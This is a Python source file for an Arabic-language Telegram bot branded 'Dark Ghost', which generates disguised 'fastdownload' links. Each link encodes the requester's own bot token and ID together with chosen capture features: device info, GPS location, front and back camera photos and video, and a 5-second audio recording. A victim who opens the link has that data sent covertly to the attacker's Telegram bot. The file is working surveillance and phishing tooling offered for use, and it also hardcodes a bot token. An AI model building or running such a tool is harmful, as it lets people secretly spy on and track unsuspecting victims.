import base64
import json
import os
import urllib.parse
import requests
import telebot
from telebot import types

# ================= الإعدادات الأساسية =================
BOT_TOKEN = "8668772206:AAFF6St_QRiNNISKzEMnedTN5PCU9Jr-8ns"
ADMIN_IDS = [8452571024]  # ضع آيدي الأدمن هنا (يمكن إضافة أكثر من آيدي مفصولين بفاصلة)
DATA_FILE = "bot_data.json"

BASE_LINKS = {
    "link1": ("fastdownload.ct.ws", "https://fastdownload.ct.ws/?u="),
    "link2": ("fastdownload.owijdhdjokes.workers.dev", "https://fastdownload.owijdhdjokes.workers.dev?u="),
}

FEATURES = {
    "inf": "📱 معلومات الهاتف (Device Info)",
    "l": "📍 الموقع الجغرافي (GPS Location)",
    "fc": "🤳 كاميرا أمامية (Front Camera)",
    "bc": "📷 كاميرا خلفية (Back Camera)",
    "fcv": "🎥 فيديو أمامي (Front Video)",
    "bcv": "🎬 فيديو خلفي (Back Video)",
    "r": "🎙️ تسجيل صوتي 5 ثواني (Audio 5s)",
}

bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")

# ================= حفظ واسترجاع البيانات =================
def load_data():
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    return {
        "force_channels": [],  # مثال: ["@channel1", -1001234567890]
        "users": {}
    }

def save_data(data):
    with open(DATA_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, ensure_ascii=False, indent=2)

db = load_data()

# حالة كل مستخدم أثناء التوليد
# user_sessions[user_id] = {"step": ..., "features": set(...), "base_link": ...}
user_sessions = {}
# حالة الأدمن لإضافة قناة
admin_waiting_channel = set()

def get_session(user_id):
    if user_id not in user_sessions:
        user_sessions[user_id] = {
            "step": "features",
            "features": set(FEATURES.keys()),  # افتراضياً الكل مفعّل مثل الصفحة
            "base_link": "link1",
        }
    return user_sessions[user_id]

# ================= الاشتراك الإجباري =================
def check_force_sub(user_id):
    if user_id in ADMIN_IDS:
        return True, []
    not_joined = []
    for ch in db.get("force_channels", []):
        try:
            member = bot.get_chat_member(ch, user_id)
            if member.status in ("left", "kicked", "restricted"):
                not_joined.append(ch)
        except Exception:
            # لو البوت ليس أدمن في القناة أو الآيدي غير صحيح نتجاهله أو نسجله
            not_joined.append(ch)
    return len(not_joined) == 0, not_joined

def send_force_sub_message(chat_id, missing_channels):
    kb = types.InlineKeyboardMarkup(row_width=1)
    for idx, ch in enumerate(missing_channels, 1):
        ch_str = str(ch)
        if ch_str.startswith("@"):
            url = f"https://t.me/{ch_str[1:]}"
        else:
            url = "https://t.me/"
        kb.add(types.InlineKeyboardButton(f"📢 الاشتراك في القناة #{idx} ({ch_str})", url=url))
    kb.add(types.InlineKeyboardButton("✅ تحققت من الاشتراك", callback_data="check_sub"))
    bot.send_message(
        chat_id,
        "⚠️ <b>عذراً، يجب الاشتراك في القنوات الإجبارية أولاً لاستخدام البوت:</b>",
        reply_markup=kb
    )

# ================= القوائم والأزرار الشفافة =================
def build_features_keyboard(selected_set):
    kb = types.InlineKeyboardMarkup(row_width=1)
    for key, label in FEATURES.items():
        mark = "✅" if key in selected_set else "⬜"
        kb.add(types.InlineKeyboardButton(f"{mark} {label}", callback_data=f"toggle_feat:{key}"))

    kb.row(
        types.InlineKeyboardButton("☑️ تحديد الكل", callback_data="feat_all"),
        types.InlineKeyboardButton("❌ إلغاء الكل", callback_data="feat_none"),
    )
    kb.add(types.InlineKeyboardButton("التالي ➡️", callback_data="go_links"))
    return kb

def build_links_keyboard(selected_link_key):
    kb = types.InlineKeyboardMarkup(row_width=1)
    for key, (title, _) in BASE_LINKS.items():
        mark = "🔘" if key == selected_link_key else "⚪"
        kb.add(types.InlineKeyboardButton(f"{mark} {title}", callback_data=f"select_link:{key}"))

    kb.row(
        types.InlineKeyboardButton("⬅️ رجوع", callback_data="back_features"),
        types.InlineKeyboardButton("التالي ➡️", callback_data="go_token"),
    )
    return kb

def build_token_keyboard():
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("⚡ إنشاء سريع للتوكن (Quick Create)", callback_data="quick_token"))
    kb.add(types.InlineKeyboardButton("⬅️ رجوع لاختيار الرابط", callback_data="back_links"))
    return kb

def build_admin_keyboard():
    kb = types.InlineKeyboardMarkup(row_width=1)
    kb.add(types.InlineKeyboardButton("➕ إضافة قناة اشتراك إجباري", callback_data="admin_add_ch"))
    kb.add(types.InlineKeyboardButton("📋 عرض القنوات الحالية", callback_data="admin_list_ch"))
    kb.add(types.InlineKeyboardButton("🗑️ حذف قناة", callback_data="admin_del_ch_menu"))
    return kb

# ================= أوامر البداية والأدمن =================
@bot.message_handler(commands=["start"])
def cmd_start(message):
    user_id = message.from_user.id
    db["users"][str(user_id)] = {
        "name": message.from_user.first_name or "",
        "username": message.from_user.username or ""
    }
    save_data(db)

    ok, missing = check_force_sub(user_id)
    if not ok:
        send_force_sub_message(message.chat.id, missing)
        return

    session = get_session(user_id)
    session["step"] = "features"

    bot.send_message(
        message.chat.id,
        f"👾 <b>الشبح المظلم  // مولّد الروابط المتقدم</b>\n"
        f"🆔 تم التقاط الآيدي الخاص بك تلقائياً: <code>{user_id}</code>\n\n"
        f"اختر المميزات المطلوبة من الأزرار ثم اضغط <b>التالي</b>:",
        reply_markup=build_features_keyboard(session["features"])
    )

@bot.message_handler(commands=["admin"])
def cmd_admin(message):
    if message.from_user.id not in ADMIN_IDS:
        bot.reply_to(message, "⛔ هذا الأمر مخصص للأدمن فقط.")
        return
    bot.send_message(
        message.chat.id,
        f"🛠️ <b>لوحة تحكم الأدمن</b>\n"
        f"👥 عدد المستخدمين: <b>{len(db['users'])}</b>\n"
        f"📢 قنوات الاشتراك الإجباري: <b>{len(db['force_channels'])}</b>",
        reply_markup=build_admin_keyboard()
    )

# ================= استقبال التوكن أو قناة الأدمن =================
@bot.message_handler(func=lambda m: True, content_types=["text"])
def handle_text(message):
    user_id = message.from_user.id
    text = message.text.strip()

    # 1) لو الأدمن بصدد إضافة قناة اشتراك إجباري
    if user_id in ADMIN_IDS and user_id in admin_waiting_channel:
        admin_waiting_channel.remove(user_id)
        ch_val = text
        # تحويل آيدي القناة الرقمي إن أمكن
        if ch_val.lstrip("-").isdigit():
            ch_val = int(ch_val)
        if ch_val not in db["force_channels"]:
            db["force_channels"].append(ch_val)
            save_data(db)
            bot.reply_to(message, f"✅ تم إضافة القناة بنجاح: <code>{ch_val}</code>", reply_markup=build_admin_keyboard())
        else:
            bot.reply_to(message, "ℹ️ القناة مضافة بالفعل.", reply_markup=build_admin_keyboard())
        return

    # تحقق الاشتراك الإجباري لباقي الرسائل
    ok, missing = check_force_sub(user_id)
    if not ok:
        send_force_sub_message(message.chat.id, missing)
        return

    session = get_session(user_id)

    # 2) لو المستخدم في خطوة إدخال التوكن
    if session.get("step") == "waiting_token":
        token = text
        verify_and_generate(message.chat.id, user_id, token, session)
        return

    bot.reply_to(message, "اكتب /start لبدء توليد رابط جديد.")

def verify_and_generate(chat_id, user_id, token, session):
    wait_msg = bot.send_message(chat_id, "⏳ جاري التحقق من التوكن وتجهيز الرابط...")

    try:
        resp = requests.get(f"https://api.telegram.org/bot{token}/getMe", timeout=10).json()
    except Exception:
        bot.edit_message_text("❌ تعذر الاتصال بـ Telegram API للتأكد من التوكن.", chat_id, wait_msg.message_id)
        return

    if not resp.get("ok"):
        bot.edit_message_text(
            "❌ <b>التوكن غير صحيح أو متوقف!</b>\nأرسل توكن بوت صحيح أو اضغط على <b>إنشاء سريع للتوكن</b>:",
            chat_id,
            wait_msg.message_id,
            reply_markup=build_token_keyboard()
        )
        return

    target_bot_info = resp["result"]
    target_bot_username = target_bot_info.get("username", "")

    # بناء باراميترات الرابط بنفس أسلوب الصفحة الأصلية
    # id + token + المميزات المحددة
    query_parts = [
        ("id", str(user_id)),
        ("token", token),
    ]
    for feat_key in session["features"]:
        query_parts.append((feat_key, ""))

    encoded_query = urllib.parse.urlencode(query_parts)
    b64_payload = base64.b64encode(encoded_query.encode("utf-8")).decode("utf-8")

    _, base_url = BASE_LINKS[session["base_link"]]
    final_link = base_url + b64_payload

    bot.delete_message(chat_id, wait_msg.message_id)

    start_hint = f"@{target_bot_username}" if target_bot_username else "البوت الخاص بك"
    bot.send_message(
        chat_id,
        f"⚠️ <b>تنبيه مهم قبل الاستخدام:</b>\n"
        f"تأكد أنك قمت بإرسال <code>/start</code> إلى بوتك ({start_hint}) أولاً حتى يتمكن من إرسال البيانات إلى آيديك <code>{user_id}</code>.\n\n"
        f"🔗 <b>الرابط الجاهز:</b>\n"
        f"<code>{final_link}</code>",
        reply_markup=types.InlineKeyboardMarkup().add(
            types.InlineKeyboardButton("🔄 توليد رابط جديد", callback_data="back_features")
        )
    )
    session["step"] = "done"

# ================= معالجة ضغطات الأزرار الشفافة =================
@bot.callback_query_handler(func=lambda call: True)
def handle_callbacks(call):
    user_id = call.from_user.id
    data = call.data

    if data == "check_sub":
        ok, missing = check_force_sub(user_id)
        if ok:
            bot.answer_callback_query(call.id, "✅ تم التحقق بنجاح!")
            bot.delete_message(call.message.chat.id, call.message.message_id)
            session = get_session(user_id)
            session["step"] = "features"
            bot.send_message(
                call.message.chat.id,
                f"👾 <b>الشبح المظلم  // مولّد الروابط المتقدم</b>\n"
                f"🆔 الآيدي الخاص بك: <code>{user_id}</code>\n\n"
                f"اختر المميزات المطلوبة ثم اضغط <b>التالي</b>:",
                reply_markup=build_features_keyboard(session["features"])
            )
        else:
            bot.answer_callback_query(call.id, "❌ لم تشترك في جميع القنوات بعد!", show_alert=True)
        return

    # فحص الاشتراك الإجباري لأي زر آخر
    ok, missing = check_force_sub(user_id)
    if not ok:
        bot.answer_callback_query(call.id, "⚠️ اشترك في القنوات الإجبارية أولاً", show_alert=True)
        send_force_sub_message(call.message.chat.id, missing)
        return

    session = get_session(user_id)

    # تبديل ميزة
    if data.startswith("toggle_feat:"):
        feat = data.split(":", 1)[1]
        if feat in session["features"]:
            session["features"].remove(feat)
        else:
            session["features"].add(feat)
        bot.edit_message_reply_markup(
            call.message.chat.id,
            call.message.message_id,
            reply_markup=build_features_keyboard(session["features"])
        )
        bot.answer_callback_query(call.id)

    elif data == "feat_all":
        session["features"] = set(FEATURES.keys())
        bot.edit_message_reply_markup(
            call.message.chat.id,
            call.message.message_id,
            reply_markup=build_features_keyboard(session["features"])
        )
        bot.answer_callback_query(call.id, "تم تحديد الكل")

    elif data == "feat_none":
        session["features"] = set()
        bot.edit_message_reply_markup(
            call.message.chat.id,
            call.message.message_id,
            reply_markup=build_features_keyboard(session["features"])
        )
        bot.answer_callback_query(call.id, "تم إلغاء الكل")

    elif data == "back_features":
        session["step"] = "features"
        bot.edit_message_text(
            f"👾 <b>الشبح المظلم  // مولّد الروابط المتقدم</b>\n"
            f"🆔 الآيدي الخاص بك: <code>{user_id}</code>\n\n"
            f"اختر المميزات المطلوبة ثم اضغط <b>التالي</b>:",
            call.message.chat.id,
            call.message.message_id,
            reply_markup=build_features_keyboard(session["features"])
        )
        bot.answer_callback_query(call.id)

    elif data == "go_links":
        if not session["features"]:
            bot.answer_callback_query(call.id, "⚠️ اختر ميزة واحدة على الأقل أولاً!", show_alert=True)
            return
        session["step"] = "links"
        bot.edit_message_text(
            "🌐 <b>اختر شكل الرابط الأساسي (Base Link):</b>",
            call.message.chat.id,
            call.message.message_id,
            reply_markup=build_links_keyboard(session["base_link"])
        )
        bot.answer_callback_query(call.id)

    elif data.startswith("select_link:"):
        link_key = data.split(":", 1)[1]
        if link_key in BASE_LINKS:
            session["base_link"] = link_key
            bot.edit_message_reply_markup(
                call.message.chat.id,
                call.message.message_id,
                reply_markup=build_links_keyboard(session["base_link"])
            )
        bot.answer_callback_query(call.id)

    elif data == "back_links":
        session["step"] = "links"
        bot.edit_message_text(
            "🌐 <b>اختر شكل الرابط الأساسي (Base Link):</b>",
            call.message.chat.id,
            call.message.message_id,
            reply_markup=build_links_keyboard(session["base_link"])
        )
        bot.answer_callback_query(call.id)

    elif data == "go_token":
        session["step"] = "waiting_token"
        bot.edit_message_text(
            f"🔑 <b>إدخال توكن البوت (Bot Token)</b>\n"
            f"• تم تحديد الآيدي الخاص بك تلقائياً: <code>{user_id}</code>\n"
            f"• أرسل التوكن الآن في رسالة، أو استخدم <b>إنشاء سريع للتوكن</b>.\n\n"
            f"<i>ملاحظة: تأكد من إرسال /start لبوتك أولاً.</i>",
            call.message.chat.id,
            call.message.message_id,
            reply_markup=build_token_keyboard()
        )
        bot.answer_callback_query(call.id)

    elif data == "quick_token":
        bot.answer_callback_query(call.id)
        bot.send_message(
            call.message.chat.id,
            "⚡ <b>الإنشاء السريع للتوكن عبر @BotFather:</b>\n\n"
            "1️⃣ ادخل إلى @BotFather وأرسل الأمر:\n"
            "<code>/newbot</code>\n"
            "2️⃣ اكتب اسم البوت ثم يوزرنيم ينتهي بـ <code>bot</code>.\n"
            "3️⃣ انسخ التوكن الذي يظهر لك وأرسله هنا مباشرة.\n"
            "4️⃣ ادخل إلى بوتك الجديد واضغط <b>Start</b> (<code>/start</code>).\n\n"
            "<i>الآيدي الخاص بك جاهز تلقائياً ولن يُطلب منك.</i>"
        )

    # ===== أزرار لوحة الأدمن =====
    elif data.startswith("admin_"):
        if user_id not in ADMIN_IDS:
            bot.answer_callback_query(call.id, "⛔ للأدمن فقط", show_alert=True)
            return

        if data == "admin_add_ch":
            admin_waiting_channel.add(user_id)
            bot.answer_callback_query(call.id)
            bot.send_message(
                call.message.chat.id,
                "➕ أرسل يوزر القناة (مثال: <code>@MyChannel</code>) أو آيدي القناة الرقمي (مثال: <code>-1001234567890</code>):"
            )

        elif data == "admin_list_ch":
            bot.answer_callback_query(call.id)
            chs = db.get("force_channels", [])
            if not chs:
                bot.send_message(call.message.chat.id, "📭 لا توجد قنوات اشتراك إجباري حالياً.", reply_markup=build_admin_keyboard())
            else:
                txt = "📋 <b>قنوات الاشتراك الإجباري الحالية:</b>\n\n" + "\n".join(f"• <code>{c}</code>" for c in chs)
                bot.send_message(call.message.chat.id, txt, reply_markup=build_admin_keyboard())

        elif data == "admin_del_ch_menu":
            chs = db.get("force_channels", [])
            if not chs:
                bot.answer_callback_query(call.id, "لا توجد قنوات لحذفها", show_alert=True)
                return
            kb = types.InlineKeyboardMarkup(row_width=1)
            for idx, c in enumerate(chs):
                kb.add(types.InlineKeyboardButton(f"❌ حذف: {c}", callback_data=f"admin_del_idx:{idx}"))
            bot.edit_message_text("اختر القناة التي تريد حذفها:", call.message.chat.id, call.message.message_id, reply_markup=kb)
            bot.answer_callback_query(call.id)

    elif data.startswith("admin_del_idx:"):
        if user_id not in ADMIN_IDS:
            return
        idx = int(data.split(":", 1)[1])
        chs = db.get("force_channels", [])
        if 0 <= idx < len(chs):
            removed = chs.pop(idx)
            save_data(db)
            bot.edit_message_text(f"✅ تم حذف القناة: <code>{removed}</code>", call.message.chat.id, call.message.message_id, reply_markup=build_admin_keyboard())
        bot.answer_callback_query(call.id)

# ================= تشغيل البوت =================
if __name__ == "__main__":
    print("Bot is running...")
    bot.infinity_polling(skip_pending=True)

